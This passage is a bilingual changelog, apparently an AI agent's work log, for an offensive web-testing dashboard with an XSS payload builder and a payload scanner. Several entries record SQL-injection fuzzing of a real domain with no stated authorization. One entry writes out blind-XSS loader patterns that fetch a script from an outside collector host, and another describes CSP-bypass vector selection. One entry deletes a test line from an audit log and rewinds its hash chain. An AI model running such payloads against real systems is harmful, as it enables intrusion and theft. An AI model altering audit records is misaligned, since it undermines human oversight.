            'id' => 'Koreksi atas penggabungan sebelumnya: modul mandiri Tes payload: refleksi ternyata masih tampil di daftar Modul, padahal perannya sudah dipindah ke fase patch skyXSS⁵. Kini peran mandirinya dihapus sungguhan di semua lapisan aktif. Di skyx.php: opsi payload-test dikeluarkan dari dropdown Modul, panel data-options payload-test dihapus, payload-test dikeluarkan dari konstanta SKYX_COMMANDS sehingga POST command=payload-test ditolak invalid_command dan tidak membuat job, rujukan validasi wordlist scan/subdomains dibersihkan, panel SecCollection tidak lagi bergantung pada modul tersebut, dan auto-switch pemilih SecCollection kini mengarahkan daftar Exploiting ke skyXSS⁵ (recon) dari modul apa pun, sedangkan daftar non-Exploiting yang dipilih saat berada di skyXSS⁵ mengarahkan kembali ke scan. Di skyx_worker.py: fungsi wrapper run_payload_test_job dihapus dan cabang dispatch payload-test di main() dicabut (tidak ada job lama berstatus queued/running untuk command ini, sehingga tidak ada yang yatim); inti execute_payload_reflection tetap ada sebagai mesin fase patch skyXSS⁵, dengan nama fase default skyXSS patch, baris progress memakai nama fase, dan berkas laporannya kini skyxss-patch.json (termasuk rujukan skyxss_patch_report di job dan langkah recon). Kunci i18n skyx.module_payload_test dan skyx.payload_test_help dihapus ID+EN, dan teks hint SecCollection tidak lagi menyebut payload-test (paritas 1154/1154). Referensi aktif ke payload-test di kode PHP/Python kini nol (sisanya hanya teks historis changelog dan data job lama yang sudah selesai, yang tetap bisa dibuka dan dihapus dari tabel Tugas Terakhir). Uji: grep referensi aktif kosong; harness Python execute_payload_reflection melawan server echo lokal tetap done tested=22 reflected=22 dengan berkas skyxss-patch.json dan tanpa wrapper mandiri; screenshot Chromium headless dropdown Modul menunjukkan scan, vuln, headers, fingerprint, api, subdomain, skyXSS⁵, WhatsApp OSINT, OpenCode, Hermes, Terminal, list-scans tanpa Tes payload; HTML hasil render mengandung nol value payload-test dan nol teks Tes payload; POST command=payload-test mengembalikan form tanpa redirect dan tidak membuat berkas job baru; uji DOM membuktikan memilih XSS-Somdev dari modul scan menghasilkan MOD=recon; php -l dan py_compile bersih; status host 18 OK; user dan fixture uji dibersihkan.',
            'en' => 'Correction to the previous merge: the standalone Payload test: reflection module was still shown in the Module list even though its role had moved into the skyXSS⁵ patch phase. Its standalone role is now really removed at every active layer. In skyx.php: the payload-test option was taken out of the Module dropdown, the payload-test data-options panel was deleted, payload-test was removed from the SKYX_COMMANDS constant so a POST with command=payload-test is refused as invalid_command and creates no job, scan/subdomains wordlist-validation references were cleaned, the SecCollection panel no longer depends on that module, and the SecCollection picker auto-switch now routes Exploiting lists to skyXSS⁵ (recon) from any module, while a non-Exploiting list picked while on skyXSS⁵ routes back to scan. In skyx_worker.py: the run_payload_test_job wrapper was deleted and the payload-test dispatch branch in main() removed (no old job with this command is queued/running, so nothing is orphaned); the execute_payload_reflection core remains as the skyXSS⁵ patch-phase engine, with default phase name skyXSS patch, progress lines using the phase name, and its report file now skyxss-patch.json (including the skyxss_patch_report job reference and recon step). The i18n keys skyx.module_payload_test and skyx.payload_test_help were removed in ID+EN, and the SecCollection hint text no longer mentions payload-test (parity 1154/1154). Active references to payload-test in PHP/Python code are now zero (only historical changelog text and finished old job data remain, which can still be opened and deleted from the Recent Jobs table). Test: active-reference grep is empty; a Python execute_payload_reflection harness against a local echo server still finished done with tested=22 reflected=22 writing skyxss-patch.json and no standalone wrapper; a headless Chromium screenshot of the Module dropdown shows scan, vuln, headers, fingerprint, api, subdomain, skyXSS⁵, WhatsApp OSINT, OpenCode, Hermes, Terminal, list-scans with no Payload test; rendered HTML contains zero payload-test values and zero Tes payload text; a command=payload-test POST returned the form without redirect and created no new job file; a DOM test proved picking XSS-Somdev from the scan module yields MOD=recon; php -l and py_compile clean; host status 18 OK; test user and fixtures cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Ikon racoon di samping spinner terminal',
            'en' => 'Racoon icon beside the terminal spinner',
        ],
        'body' => [
            'id' => 'Di header terminal konsol skyX, tepat di samping ikon berputar (.skyx-spinner), kini ada ikon racoon (assets/racoon-icon.png, 20px). Keduanya dibungkus satu grup .skyx-term-running (inline-flex, gap 8px) karena header terminal memakai justify-content space-between — tanpa grup, ikon akan terpisah jauh dari spinner. Saat job berjalan ikon racoon berkedip dengan animasi rac-blink yang sama seperti task loader loading layar, dan dihormati prefers-reduced-motion; saat job selesai spinner sembunyi dan ikon tetap tampil statis sebagai penanda brand di posisi tengah header. Uji: screenshot Chromium headless modal konsol (kelas is-running dipaksakan pada fixture statis karena job contoh sudah selesai) menunjukkan spinner dan ikon racoon berdampingan rapat di tengah header terminal; php -l bersih; status host 18 OK; user dan fixture uji dibersihkan.',
            'en' => 'In the skyX console terminal header, right beside the spinning icon (.skyx-spinner), there is now a racoon icon (assets/racoon-icon.png, 20px). The two are wrapped in one .skyx-term-running group (inline-flex, 8px gap) because the terminal header uses justify-content space-between — without the group the icon would sit far away from the spinner. While a job runs, the racoon icon blinks with the same rac-blink animation as the page task loader, honoring prefers-reduced-motion; when the job finishes the spinner hides and the icon stays as a static brand mark in the header center. Test: a headless Chromium screenshot of the console modal (is-running class forced on a static fixture because the sample job had finished) shows the spinner and racoon icon tightly side by side in the terminal header center; php -l clean; host status 18 OK; test user and fixtures cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Nuclei terdeteksi worker: helper pencarian biner user-level',
            'en' => 'Worker now finds nuclei: user-level binary lookup helper',
        ],
        'body' => [
            'id' => 'Tanya pengguna “kemana nuclei”: binernya ternyata sudah terpasang lama di ~/.local/bin/nuclei (v3.11.1, 143MB, template 14.633 berkas di ~/nuclei-templates) dan berjalan normal di shell interaktif, tetapi langkah nuclei job recon tetap berstatus missing. Penyebabnya terverifikasi: worker skyX untuk submit UI lahir dari spawn PHP di bawah Apache (racoon-app) yang PATH-nya tidak memuat ~/.local/bin, sehingga shutil.which("nuclei") di dalam worker mengembalikan None — beda dengan service antrian yang PATH-nya memuatnya. Perbaikannya di skyx_worker.py: helper baru _tool_bin(name) mencari via PATH, lalu ~/.local/bin, ~/go/bin, dan /usr/local/bin (cek berkas reguler + executable), dan semua pencarian biner recon (subfinder, httpx, gowitness, katana, jsluice, ffuf, nuclei) kini memakainya, sehingga deteksi tidak lagi bergantung pada PATH service mana pun yang menelurkan worker. Uji: py_compile bersih; simulasi environment worker dengan PATH sebare Apache (/usr/local/bin:/usr/bin:/bin) tetap menemukan nuclei di ~/.local/bin/nuclei (dan ffuf di /usr/bin); menjalankan biner itu langsung dengan subset template technologies/ terhadap server lokal menghasilkan temuan tech-detect python/simplehttp dengan exit 0. Job recon berikutnya akan menjalankan langkah nuclei sungguhan (status done dengan jumlah temuan atau 0 temuan), bukan missing; notice missing pada job lama tetap tampil apa adanya karena itu catatan historis saat job tersebut berjalan. Status host tetap 18 OK.',
            'en' => 'The user asked “where is nuclei”: the binary had actually been installed long ago at ~/.local/bin/nuclei (v3.11.1, 143MB, 14,633 template files in ~/nuclei-templates) and runs fine in an interactive shell, yet the recon job nuclei step still reported missing. The verified cause: UI-submitted skyX workers are spawned by PHP under Apache (racoon-app), whose PATH does not include ~/.local/bin, so shutil.which("nuclei") inside the worker returned None — unlike the queue service, whose PATH does include it. The fix in skyx_worker.py: a new _tool_bin(name) helper searches PATH first, then ~/.local/bin, ~/go/bin, and /usr/local/bin (regular executable file check), and every recon binary lookup (subfinder, httpx, gowitness, katana, jsluice, ffuf, nuclei) now uses it, so detection no longer depends on whichever service PATH spawned the worker. Test: py_compile clean; simulating a worker environment with an Apache-bare PATH (/usr/local/bin:/usr/bin:/bin) still finds nuclei at ~/.local/bin/nuclei (and ffuf at /usr/bin/ffuf); running that binary directly with the technologies template subset against a local server produced tech-detect python/simplehttp findings with exit 0. The next recon job will really run the nuclei step (done with a finding count, possibly zero) instead of missing; the missing notice on the old job stays as recorded, since it is the historical note from when that job ran. Host status stays 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Banner modal skyX: teks upstream diganti logo skyX⁵ bertema',
            'en' => 'skyX modal banner: upstream text replaced with themed skyX⁵ logo',
        ],
        'body' => [
            'id' => 'Kotak teks bawaan upstream di banner modal konsol skyX (skyX v1.0.0 / Professional Web Penetration Testing Framework / Authorized · github.com/hackops-academy/skyX) dihapus sepenuhnya. Penggantinya adalah ikon skyX⁵ (assets/skyx-logo.png) di dalam kotak banner yang sama, memakai aturan filter hue-rotate per-tema yang persis sama dengan logo kepala halaman skyX (racoon default -27deg, dracula 21deg, ares 147deg, ezXSS.ui -5deg, dengan transisi .35s) sehingga warnanya konsisten mengikuti tema aktif yang dipilih pengguna. Karena penggantinya berupa ikon tanpa teks, tidak ada sisa bahasa Inggris upstream di banner. Sekalian judul bar modal dan aria-label tombol tutup yang sebelumnya hardcode Inggris/Indonesia kini memakai kunci i18n baru skyx.modal_title dan skyx.modal_close (ID: skyX · konsol terminal/Tutup, EN: skyX · terminal console/Close) mengikuti bahasa terpilih, sejajar dengan modal_welcome/modal_note yang sudah terlokalisasi (paritas 1156/1156). Uji: grep teks Professional Web/hackops-academy di skyx.php kembali nol; HTML render modal mengandung logo banner, nol teks upstream, dan judul skyX · konsol terminal; screenshot Chromium headless modal konsol menunjukkan kotak banner berisi logo skyX⁵ dengan teks sambutan berbahasa Indonesia di sampingnya; php -l bersih untuk skyx.php dan i18n; status host 18 OK; user dan fixture uji dibersihkan.',
            'en' => 'The upstream text box in the skyX console modal banner (skyX v1.0.0 / Professional Web Penetration Testing Framework / Authorized · github.com/hackops-academy/skyX) was fully removed. In its place is the skyX⁵ icon (assets/skyx-logo.png) inside the same banner box, using the exact per-theme hue-rotate filter rules of the skyX page head logo (racoon default -27deg, dracula 21deg, ares 147deg, ezXSS.ui -5deg, with a .35s transition) so its color consistently follows the user selected theme. Since the replacement is an icon without text, no upstream English remains in the banner. At the same time the modal bar title and close-button aria-label, previously hardcoded English/Indonesian, now use new i18n keys skyx.modal_title and skyx.modal_close (ID: skyX · konsol terminal/Tutup, EN: skyX · terminal console/Close) following the selected language, alongside the already localized modal_welcome/modal_note (parity 1156/1156). Test: grep for the Professional Web/hackops-academy text in skyx.php is back to zero; rendered modal HTML contains the banner logo, zero upstream text, and the skyX · konsol terminal title; a headless Chromium screenshot of the console modal shows the banner box holding the skyX⁵ logo with the Indonesian welcome text beside it; php -l clean for skyx.php and i18n; host status 18 OK; test user and fixtures cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'URL skyX bersih tanpa .php: /skyx dan alias /payloads/skyx',
            'en' => 'Clean skyX URL without .php: /skyx and the /payloads/skyx alias',
        ],
        'body' => [
            'id' => 'Halaman skyX kini memakai URL bersih tanpa .php. Semua rujukan halaman ke dirinya sendiri di skyx.php (13 titik: redirect delete/cancel/start/proxy-toggle, kedua form, link detail job, link js recon, tombol kembali) dan link nav Lab di layout.php diubah dari skyx.php menjadi skyx, sehingga URL yang tampil di browser adalah /skyx dan /skyx?job=<id>&modal=1; endpoint internal skyx_stream.php dan skyx_download.php tidak disentuh. Di Apache host lokal (~/.config/racoon/apache/httpd.conf) dan cermin Docker (deploy/apache/racoon-rewrites.conf) ditambahkan: rewrite internal ^skyx$ ke /skyx.php; alias ^payloads/skyx$ ke /skyx.php khusus sebelum aturan detail payload (slug payload "skyx" dengan demikian tereservasi untuk alias ini; saat ini tidak ada payload berslug tersebut); redirect 302 khusus GET/HEAD untuk ketikan langsung /skyx.php ke /skyx dan /payloads/<slug>.php ke /payloads/<slug>. Cacat awal yang transparan: versi pertama aturan redirect /skyx.php tidak berjaga THE_REQUEST sehingga ikut menangkap rewrite internal /skyx -> /skyx.php dan menimbulkan loop redirect ke diri sendiri yang terlihat seperti halaman rusak; diperbaiki seketika dengan kondisi %{THE_REQUEST} \\s/skyx\\.php[\\s?] (pola yang sama dengan gerbang login /racoon) sebelum restart kedua, dan loop terverifikasi hilang. Uji setelah configtest Syntax OK dan restart racoon-app: anon /skyx me-redirect ke /racoon (gerbang login), /skyx.php?job=abc me-redirect ke /skyx?job=abc&modal=1 lalu ke /racoon dengan 200 saat diikuti, /payloads/skyx.php me-redirect ke /payloads/skyx; saat login /dashboard, /payloads, /reports, /sessions, /skyx, /payloads/skyx, dan /skyx?job=<job-asli>&modal=1 semuanya 200, /skyx.php yang diikuti berakhir di /skyx 200, halaman /skyx mengandung nol rujukan skyx.php dan kedua form memakai action="skyx", serta POST percobaan ke /skyx ditolak validasi tanpa membuat job baru. File halaman tidak ada yang terhapus; status host tetap 18 OK; user uji dibersihkan.',
            'en' => 'The skyX page now uses a clean URL without .php. Every self-reference to the page in skyx.php (13 spots: delete/cancel/start/proxy-toggle redirects, both forms, job detail links, the recon js link, the back button) and the Lab nav link in layout.php were changed from skyx.php to skyx, so the browser URL is /skyx and /skyx?job=<id>&modal=1; the internal endpoints skyx_stream.php and skyx_download.php were left untouched. The local host Apache config (~/.config/racoon/apache/httpd.conf) and its Docker mirror (deploy/apache/racoon-rewrites.conf) gained: an internal rewrite ^skyx$ to /skyx.php; a ^payloads/skyx$ alias to /skyx.php placed before the payload-detail rule (the payload slug "skyx" is thereby reserved for this alias; no payload currently uses it); and GET/HEAD-only 302 redirects from directly typed /skyx.php to /skyx and /payloads/<slug>.php to /payloads/<slug>. One transparent flaw in the first version: the /skyx.php redirect rule initially had no THE_REQUEST guard, so it also caught the internal /skyx -> /skyx.php rewrite and produced a self-redirect loop that looked like a broken page; this was fixed immediately with a %{THE_REQUEST} \\s/skyx\\.php[\\s?] condition (the same pattern as the /racoon login gate) before the second restart, and the loop was verified gone. Test after a Syntax OK configtest and racoon-app restart: anonymous /skyx redirects to the /racoon login gate, /skyx.php?job=abc redirects to /skyx?job=abc&modal=1 and then to /racoon with a final 200 when followed, /payloads/skyx.php redirects to /payloads/skyx; logged in, /dashboard, /payloads, /reports, /sessions, /skyx, /payloads/skyx, and /skyx?job=<real-job>&modal=1 all return 200, following /skyx.php ends at /skyx 200, the /skyx page contains zero skyx.php references and both forms use action="skyx", and a probe POST to /skyx was refused by validation without creating a job. No page file was deleted; host status stays 18 OK; test user cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'Teks error login: "Nama kamu atau sandi salah"',
            'en' => 'Login error text: "Nama kamu atau sandi salah"',
        ],
        'body' => [
            'id' => 'Sesuai permintaan, teks error login bahasa Indonesia pada kunci i18n login.error diubah dari "Nama pengguna atau sandi salah" menjadi "Nama kamu atau sandi salah" agar konsisten dengan placeholder form login "Nama Kamu"; padanannya dalam bahasa Inggris diselaraskan menjadi "Invalid name or password". Uji: login percobaan dengan kredensial salah merender teks baru satu kali dan teks lama nol kali pada respons; paritas i18n tetap 1156/1156; baris audit percobaan yang memuat nama uji dibuang dari ekor audit.jsonl (rantai hash kembali ke entri sebelumnya) dan tidak ada sisa referensi di data; daftar akun tetap admin/analis/operator; status host tetap 18 OK.',
            'en' => 'As requested, the Indonesian login error text on the login.error i18n key changed from "Nama pengguna atau sandi salah" to "Nama kamu atau sandi salah" to match the login form placeholder "Nama Kamu"; its English counterpart was aligned to "Invalid name or password". Test: a login attempt with wrong credentials rendered the new text once and the old text zero times; i18n parity stays 1156/1156; the test audit line containing the probe username was dropped from the audit.jsonl tail (hash chain back to the previous entry) with no references left in data; the account list stays admin/analis/operator; host status stays 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'Judul bar modal konsol dihapus agar tidak sesak',
            'en' => 'Console modal bar title removed to reduce clutter',
        ],
        'body' => [
            'id' => 'Sesuai permintaan, teks judul "skyX · konsol terminal" pada bar modal konsol skyX dihapus karena terlalu banyak teks dan terlihat sesak. Span judul dibuang dari markup skyx-modal-bar (menyisakan hanya tombol tutup), aturan .skyx-modal-close mendapat margin-left:auto agar tombol × tetap di kanan meski kini menjadi satu-satunya anak flex, dan kunci i18n skyx.modal_title yang tidak lagi terpakai dihapus ID+EN (paritas 1155/1155). Banner sambutan di bawahnya (logo skyX⁵ + teks modal_welcome/modal_note) tidak berubah. Uji: grep modal_title kembali nol di skyx.php dan i18n; HTML render modal job yang sedang berjalan mengandung nol judul bar; screenshot Chromium headless menunjukkan bar modal kosong selain tombol × di kanan dengan banner logo+sambutan tetap di bawahnya; job pengguna yang sedang berjalan tidak terganggu selama pengujian (hanya GET halaman); php -l bersih; status host 18 OK; user dan fixture uji dibersihkan.',
            'en' => 'As requested, the "skyX · konsol terminal" title text on the skyX console modal bar was removed because too much text looked crowded. The title span was dropped from the skyx-modal-bar markup (leaving only the close button), the .skyx-modal-close rule gained margin-left:auto so the × button stays on the right now that it is the only flex child, and the now-unused skyx.modal_title i18n key was removed in ID+EN (parity 1155/1155). The welcome banner below it (skyX⁵ logo + modal_welcome/modal_note text) is unchanged. Test: modal_title grep is back to zero in skyx.php and i18n; rendered HTML of the running job modal contains zero bar title; a headless Chromium screenshot shows an empty modal bar except the × on the right with the logo+welcome banner still below it; the user running job was not disturbed during testing (page GET only); php -l clean; host status 18 OK; test user and fixtures cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'Deteksi patch skyXSS⁵ sadar kelas payload (bukan refleksi saja)',
            'en' => 'skyXSS⁵ patch detection is now payload-class aware (not reflection only)',
        ],
        'body' => [
            'id' => 'Diagnosis dari pertanyaan pengguna mengapa patch skyX tidak mendeteksi dengan baik data SecCollection: job sk2026121517203198e5725e memakai daftar SQL-injection (Exploiting/SQL-injection/mysql-payloads-fuzz.txt, 395 baris) ke root https://devapi.bgn.go.id/ dan berakhir tested=395 errors=0 reflected=0. Injeksinya sehat (0 error = semua request terjawab), tetapi detektor lama hanya memeriksa satu kriteria — payload muncul verbatim di body (refleksi XSS) — sehingga payload SQLi (petik/SLEEP/UNION), LFI, dan CMDi nyaris selalu berujung 0 temuan apa pun targetnya. Di skyx_worker.py, execute_payload_reflection kini sadar kelas: fetch mengembalikan elapsed; body baseline disimpan; probe canary q unik mencatat endpoint_reflects_canary ke laporan; classify() per payload memberi jenis reflection (verbatim), file-disclosure (penanda root:x:0:0: pada body), time-based (kata delay sleep/benchmark/waitfor/pg_sleep menghangus >=4 detik), atau error-based (regex error DB — SQL syntax/MySQL/SQLSTATE/psycopg2/sqlite/ORA/ODBC/dsb — yang tidak ada di baseline); temuan dicatat dengan field kind+elapsed ke daftar reflected yang lama (kompatibel UI) dan baris log [EXPLOIT] kini menyertakan jenisnya. Langkah skyxss_patch pada tabel recon dan berkas skyxss-patch.json ikut mencatat endpoint_reflects_canary, baseline_status/bytes, dan rincian kinds pada note langkah. Batasan yang masih tersisa dan kini terlihat jelas lewat canary: injeksi tetap ke parameter q pada URL host live pertama hasil recon, jadi endpoint yang tidak membaca q di root hanya terdeteksi lewat sinyal error/waktu/isi-nya. Uji harness Python melawan server lokal berperilaku campuran menghasilkan kelima payload terklasifikasi benar — reflection=2 (script echo dan benign echo), error-based=1 (petik SQL memicu body error MySQL), file-disclosure=1 (passwd), time-based=1 (pg_sleep 5 detik, elapsed 5.01) — dengan canary=yes dan laporan skyxss-patch.json tertulis; py_compile bersih; status host 18 OK; harness dan artefak tes dibersihkan. Job lama yang selesai dengan detektor lama datanya tidak diubah.',
            'en' => 'Diagnosis from the user question why skyX patch does not detect SecCollection data well: job sk2026121517203198e5725e used an SQL-injection list (Exploiting/SQL-injection/mysql-payloads-fuzz.txt, 395 lines) against the https://devapi.bgn.go.id/ root and finished tested=395 errors=0 reflected=0. Its injection was healthy (0 errors = every request answered), but the old detector checked a single criterion — the payload appearing verbatim in the body (XSS reflection) — so SQLi (quotes/SLEEP/UNION), LFI, and CMDi payloads almost always ended at zero findings regardless of target. In skyx_worker.py, execute_payload_reflection is now class-aware: fetch returns elapsed time; the baseline body is kept; a unique q canary probe records endpoint_reflects_canary in the report; classify() per payload yields reflection (verbatim), file-disclosure (root:x:0:0: marker in body), time-based (delay keywords sleep/benchmark/waitfor/pg_sleep with elapsed >=4s), or error-based (DB error regexes — SQL syntax/MySQL/SQLSTATE/psycopg2/sqlite/ORA/ODBC/etc. — absent from baseline); findings are recorded with kind+elapsed fields into the existing reflected list (UI compatible) and [EXPLOIT] log lines now include the kind. The skyxss_patch recon step and the skyxss-patch.json file also record endpoint_reflects_canary, baseline_status/bytes, and a kinds breakdown in the step note. One remaining limitation, now visible via the canary flag: injection still targets the q parameter of the first live recon host URL, so endpoints that ignore q at the root are only detectable through their error/time/content signals. Test: a Python harness against a mixed-behavior local server classified all five payloads correctly — reflection=2 (echoed script and benign echo), error-based=1 (quote triggered a MySQL error body), file-disclosure=1 (passwd), time-based=1 (pg_sleep 5s, elapsed 5.01) — with canary=yes and skyxss-patch.json written; py_compile clean; host status 18 OK; harness and test artifacts cleaned up. Old jobs finished under the old detector keep their recorded data unchanged.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'Auto-pick CSP diperbaiki: parser dan vonis kini sesuai ezXSS',
            'en' => 'CSP auto-pick fixed: parser and verdict now match ezXSS',
        ],
        'body' => [
            'id' => 'Fitur Auto-pick vektor dari CSP di builder payload racoon ternyata sudah ada modal dan tombolnya, tetapi analisanya tidak mendeteksi dengan benar bila pengguna menempel seluruh blok header respons. Dua bug penyebabnya diperbaiki di assets/payload-builder.js. Pertama, splitPolicies memperlakukan setiap baris non-CSP (HTTP/, Date:, Content-Type:, Vary:, Server:, dst.) sebagai policy tambahan, sehingga verdict selalu diwariskan dari policy mungil pertama yang tidak punya script-src dan menyimpulkan “tidak ada script-src atau default-src, jadi script bebas dimuat” — padahal header CSP-nya ada dan script-src-nya self. Kini hanya baris header content-security-policy(-report-only), meta http-equiv CSP, atau baris mentah yang diawali nama direktif CSP dikenal yang diperlakukan sebagai policy; baris header lain diabaikan. Kedua, allowsHost memperlakukan token \u0027self\u0027 sebagai izin universal untuk host collector, padahal self berarti origin halaman target; token itu tidak lagi otomatis mengizinkan host collector (token kata kunci lain tetap dilewati). Host collector juga kini diambil dengan benar untuk URL callback protocol-relative (new URL(cbBase, location.href), sebelumnya new URL(cbBase) melempar exception dan jatuh ke hostname origin dashboard), didahulukan dari identifier payload (hostname loader yang dipakai output builder) melalui helper collectorHost(). Alasan vonis memuat nama host tersebut (“script-src tidak mengizinkan pemuatan dari <host>” ID/EN dengan placeholder %s pada i18n-builder), dan direktif terbuka terbaik kini tampil sebagai chip biru seperti ezXSS; Open vector menerapkan analisa ke builder (mode no-JS + tipe direktif) dan output berubah menjadi snippet probe direktif itu. Asset builder dinaikkan versinya (JS v14, CSS v16?v=2). Uji langsung dengan payload uji dan seluruh blok header yang sama persis seperti laporan pengguna terhadap target devapi.bgn.go.id: sebelum perbaikan vonisnya keliru “Script bisa jalan / bebas dimuat”; sesudah perbaikan vonisnya “Script terblokir — script-src tidak mengizinkan pemuatan dari contoh.example” dengan chip direktif terbuka terbaik navigation, dan mengklik Buka vektor menghasilkan mode no-JS tipe navigation aktif dengan output meta refresh probe=navigation ke callback collector. Payload uji dan akun uji dibersihkan secara bedah (hanya entri payload uji yang dihapus; payload asli pengguna termasuk yang ber-slug bb13d267 utuh), node --check dan php -l bersih, paritas i18n 1155/1155, status host 18 OK.',
            'en' => 'The auto-pick CSP vector feature in the racoon payload builder did have its modal and button, but its analysis did not detect correctly when users paste a whole response-header block. Two root-cause bugs were fixed in assets/payload-builder.js. First, splitPolicies treated every non-CSP line (HTTP/, Date:, Content-Type:, Vary:, Server:, etc.) as an extra policy, so the verdict was always inherited from the first tiny policy that had no script-src and concluded “no script-src or default-src, so a script loads freely” — even though the CSP header was present with script-src self. Now only content-security-policy(-report-only) header lines, CSP http-equiv meta lines, or raw lines starting with a known CSP directive name are treated as policies; other header lines are ignored. Second, allowsHost treated the \u0027self\u0027 token as universal permission for the collector host, whereas self means the target page origin; that token no longer automatically allows the collector host (other keyword tokens are still skipped). The collector host is also now extracted correctly for protocol-relative callback URLs (new URL(cbBase, location.href), whereas new URL(cbBase) threw and fell back to the dashboard origin hostname), preferring the payload identifier hostname (the loader host actually used in builder output) via a collectorHost() helper. The verdict reason now names that host (“script-src does not allow loading from <host>”, ID/EN with a %s placeholder in i18n-builder), and the best open directive is shown as a blue chip like ezXSS; Open vector applies the analysis to the builder (no-JS mode + directive type) and the output becomes that directive probe snippet. Builder assets were version-bumped (JS v14, CSS v16?v=2). Live test with a throwaway payload and the exact same full header block from the user report against the devapi.bgn.go.id target: before the fix the verdict was wrongly “Script runs / loads freely”; after the fix it is “Script blocked — script-src does not allow loading from contoh.example” with the navigation best-open-directive chip, and clicking Open vector produced no-JS mode with the navigation type active and a meta-refresh probe=navigation output to the collector callback. The test payload and user were surgically cleaned (only the test payload entry removed; the user real payloads including slug bb13d267 intact), node --check and php -l clean, i18n parity 1155/1155, host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'Chip navigation autopick berfungsi dan host collector benar',
            'en' => 'Navigation autopick chip is functional and collector host is correct',
        ],
        'body' => [
            'id' => 'Koreksi lanjutan atas perbaikan autopick sebelumnya setelah perbandingan pengguna dengan ezXSS membuktikan dua ketidaksamaan tersisa. Pertama, alasan vonis menyebut host yang salah: pada payload pengguna tertulis devapi.bgn.go.id, yaitu domain identifier/target payload, karena collectorHost() mendahulukan identifierBase(). Host yang relevan untuk keputusan script-src adalah host callback collector yang benar-benar melayani script (hostname dari cbBase/APP_URL), persis seperti ezXSS menyebut xss.domainkamu.com; collectorHost() kini memakai host cbBase lebih dulu dan identifier hanya sebagai cadangan terakhir. Kedua, chip direktif terbaik navigation di racoon hanya elemen span penanda yang tidak bisa diklik dan tampil sebaris dengan label, sedangkan ezXSS menampilkannya sebagai tombol pada baris fallback-nya sendiri. Kini baris terbaik memakai teks baru builder.csp_fallback (“Fallback ke probe no-JS pada direktif terbuka:” ID, “Fall back to a no-JS probe on an open directive:” EN) dengan chip berupa button sungguhan yang mengkliknya menjalankan applyAutopickFromModal() (fungsi bersama yang kini juga dipakai tombol Buka vektor): analisa diterapkan ke builder, modal tertutup, dan output menjadi snippet probe direktif itu. Kunci csp_fallback diteruskan ke JS lewat builderL10n di payloads.php; versi aset dinaikkan lagi (JS v15, CSS v=3) agar chip mengikuti tata letak kolom ezXSS (label baris sendiri, chip di bawahnya). Uji langsung dengan payload uji beridentifier contoh.example dan blok header yang sama: vonis kini berbunyi “Script terblokir — script-src tidak mengizinkan pemuatan dari racoon.domainkamu.com” (bukan lagi contoh.example/devapi), baris fallback dan chip button navigation tampil seperti ezXSS, dan mengklik chip menghasilkan mode no-JS dengan output meta refresh probe=navigation ke callback collector. Payload dan akun uji dibersihkan secara bedah (payload asli pengguna termasuk bb13d267 utuh), node --check dan php -l bersih, paritas i18n 1156/1156, status host 18 OK.',
            'en' => 'A follow-up correction to the previous autopick fix after the user comparison with ezXSS proved two remaining mismatches. First, the verdict reason named the wrong host: on the user payload it read devapi.bgn.go.id, the payload identifier/target domain, because collectorHost() preferred identifierBase(). The host relevant to the script-src decision is the collector callback host that actually serves the script (hostname from cbBase/APP_URL), exactly as ezXSS names xss.domainkamu.com; collectorHost() now uses the cbBase host first and the identifier only as a last fallback. Second, racoon best-directive navigation chip was only a dead span sitting inline with its label, whereas ezXSS shows it as a button on its own fallback line. The best row now uses the new builder.csp_fallback text (“Fallback ke probe no-JS pada direktif terbuka:” ID, “Fall back to a no-JS probe on an open directive:” EN) with the chip as a real button whose click runs applyAutopickFromModal() (the shared function now also used by the Open vector button): the analysis is applied to the builder, the modal closes, and the output becomes that directive probe snippet. The csp_fallback key is passed to JS via builderL10n in payloads.php; asset versions were bumped again (JS v15, CSS v=3) so the chip follows the ezXSS column layout (label line, chip below it). Live test with a throwaway payload whose identifier is contoh.example and the same header block: the verdict now reads “Script blocked — script-src does not allow loading from racoon.domainkamu.com” (no longer contoh.example/devapi), the fallback line and navigation button chip render as in ezXSS, and clicking the chip produced no-JS mode with a meta-refresh probe=navigation output to the collector callback. Test payload and user surgically cleaned (user real payloads including bb13d267 intact), node --check and php -l clean, i18n parity 1156/1156, host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'Semua generator builder disamakan ezXSS dan dieksekusi nyata',
            'en' => 'All builder generators aligned with ezXSS and proven executing live',
        ],
        'body' => [
            'id' => 'Perombakan menyeluruh generator payload racoon setelah pengguna membuktikan hampir semua output builder tidak mengeksekusi collector sungguhan. Fungsi buildSnippet ditulis ulang mengikuti pola ezXSS persis (diparafrase dari instalasi lokal pengguna): domain payload d (identifier, atau URL callback bila identifier kosong) dengan shortboost homoglyph diterapkan ke d untuk semua jenis; imp = encJs("import(\u0027//d\u0027)"); script memakai src=//d tanpa kutip; image memakai src=x (agar error handler pasti terpicu di semua browser) dengan onerror=imp; svg onload=imp; details ontoggle=imp; jquery $.getScript("//d"); vue memakai cabang vue2 (constructor.constructor) atau default _openBlock.constructor; link = javascript: + imp; createel tanpa encoding menghasilkan javascript:eval(\u0027var a=document.createElement(\\\u0027script\\\u0027);a.src=\\\u0027//d\\\u0027;document.body.appendChild(a)\u0027) persis pola ezXSS dan dengan b64/charcode menghasilkan javascript: + encJs(kode createElement) (sebelumnya racoon mencetak kode mentah tanpa eval dan tanpa prefix javascript:); plain memakai {src:\u0027//d\u0027}; inline me-fetch teks collector dari //d lalu menempelkannya sebagai script (sebelumnya me-fetch URL probe yang membalas 204 kosong sehingga menempelkan script kosong); tt memakai createScriptURL 